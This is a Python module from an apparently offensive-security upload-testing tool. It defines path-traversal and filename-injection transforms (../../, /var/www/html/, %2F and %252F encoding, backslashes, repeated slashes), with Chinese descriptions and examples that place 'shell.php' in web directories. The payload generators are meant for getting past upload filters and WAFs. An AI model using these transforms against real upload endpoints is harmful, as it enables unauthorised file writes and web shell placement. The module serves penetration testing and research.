"""F · Path traversal and filename-injection filename skeletons."""

from __future__ import annotations

from dataclasses import replace
from urllib.parse import quote

from ..core.model import UploadPayload, UploadTransform
from ..core.utils import basename
from .base import ALL_PARSERS, make_transform

CATEGORY = "path"


def _relative(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename="../../upload/" + payload.filename)


def _absolute(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename="/var/www/html/" + basename(payload.filename))


def _filename_injection(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename=payload.filename + "/../../{TARGET_DIR}/x")


def _url_encoded(payload: UploadPayload) -> UploadPayload:
    name = payload.filename.replace("\\", "/")
    if "/" in name:
        return replace(payload, filename=name.replace("/", "%2F"))
    return replace(payload, filename="..%2F..%2F" + name)


def _double_url_encoded(payload: UploadPayload) -> UploadPayload:
    name = payload.filename.replace("\\", "/")
    if "%" in name:
        return replace(payload, filename=name.replace("%", "%25"))
    if "/" in name:
        once = quote(name, safe="").replace(".", "%2E")
        return replace(payload, filename=once.replace("%", "%25"))
    return replace(
        payload,
        filename="%252E%252E%252F%252E%252E%252F" + name.replace(".", "%252E"),
    )


def _backslash(payload: UploadPayload) -> UploadPayload:
    name = payload.filename.replace("\\", "/")
    if "/" in name:
        return replace(payload, filename=name.replace("/", "\\"))
    return replace(payload, filename="..\\..\\" + name)


def _leading_slash(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename="/" + payload.filename.lstrip("/"))


def _repeated_slashes(payload: UploadPayload) -> UploadPayload:
    name = payload.filename.replace("\\", "/")
    if "/" in name:
        return replace(payload, filename=name.replace("/", "//"))
    return replace(payload, filename="//" + name)


TRANSFORMS: list[UploadTransform] = [
    make_transform(
        id="path_relative_traversal",
        name="相对路径穿越（../../upload/）",
        category=CATEGORY,
        description="在文件名前添加相对上传目录的路径片段，观察应用是否保留客户端提供的路径。",
        applicable_when=["upload_path_controlled", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=_relative,
        example="shell.php → ../../upload/shell.php",
        risk_note="需要上传组件接受客户端路径且目标目录可写；路径规范化/权限检查常使其失效。",
    ),
    make_transform(
        id="path_absolute",
        name="绝对路径（/var/www/html/）",
        category=CATEGORY,
        description="将文件名改为常见 Web 根目录下的绝对路径骨架；不发送也不写入文件。",
        applicable_when=["upload_path_controlled", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=_absolute,
        example="/var/www/html/shell.php",
        risk_note="绝对路径仅是文档示例；实际根目录因环境而异，权限与规范化检查通常拦下。",
    ),
    make_transform(
        id="path_filename_injection",
        name="文件名注入（追加 /../../）",
        category=CATEGORY,
        description="在合法文件名后追加路径分隔与穿越片段，目标目录保持 {TARGET_DIR} 占位。",
        applicable_when=["upload_path_controlled", "filename_sanitized", "race_possible"],
        parser_scope=ALL_PARSERS,
        fn=_filename_injection,
        example="shell.php/../../{TARGET_DIR}/x",
        risk_note="能否写入目标目录取决于路径映射、权限与并发窗口；不保证成功。",
    ),
    make_transform(
        id="path_url_encoded",
        name="URL 编码路径（%2F）",
        category=CATEGORY,
        description="将路径分隔符编码为 %2F；无路径时增加 ..%2F..%2F 前缀。",
        applicable_when=["upload_path_controlled", "filename_regex_block", "waf_regex_php"],
        parser_scope=ALL_PARSERS,
        fn=_url_encoded,
        example="../../upload/shell.php → ..%2F..%2Fupload%2Fshell.php",
        risk_note="不同层对 URL 编码的解码次数不同；通常还会被再次规范化。",
    ),
    make_transform(
        id="path_double_url_encoded",
        name="双 URL 编码路径（%252F）",
        category=CATEGORY,
        description="对已有 % 再编码一次；无编码输入时使用 %252E/%252F 穿越前缀。",
        applicable_when=["upload_path_controlled", "waf_regex_php", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_double_url_encoded,
        example="../../upload/shell.php → %252E%252E%252F%252E%252E%252Fupload...",
        risk_note="仅当多个组件对同一字符串解码次数不一致时才可能产生差异。",
    ),
    make_transform(
        id="path_backslash",
        name="反斜杠路径（..\\..\\）",
        category=CATEGORY,
        description="使用反斜杠作为路径分隔符；在 Windows/IIS 与部分规范化实现中行为不同。",
        applicable_when=["upload_path_controlled", "iis_only", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=_backslash,
        example="shell.php → ..\\..\\shell.php",
        risk_note="Linux 目标通常把反斜杠当普通文件名字符；Windows 才可能按分隔符处理。",
    ),
    make_transform(
        id="path_leading_slash",
        name="前导斜杠（/shell.php）",
        category=CATEGORY,
        description="在文件名最前添加斜杠，观察拼接绝对路径还是相对路径。",
        applicable_when=["upload_path_controlled", "filename_sanitized"],
        parser_scope=ALL_PARSERS,
        fn=_leading_slash,
        example="shell.php → /shell.php",
        risk_note="通常会被应用 join/规范化逻辑处理；不能据此假定可写到任意路径。",
    ),
    make_transform(
        id="path_repeated_slashes",
        name="重复斜杠（//）",
        category=CATEGORY,
        description="将已有分隔符替换为双斜杠；没有路径时前导 //，测试规范化与合并逻辑。",
        applicable_when=["upload_path_controlled", "filename_regex_block"],
        parser_scope=ALL_PARSERS,
        fn=_repeated_slashes,
        example="shell.php → //shell.php",
        risk_note="文件系统/URI 规范化通常会合并重复斜杠；仅作差异提示。",
    ),
]
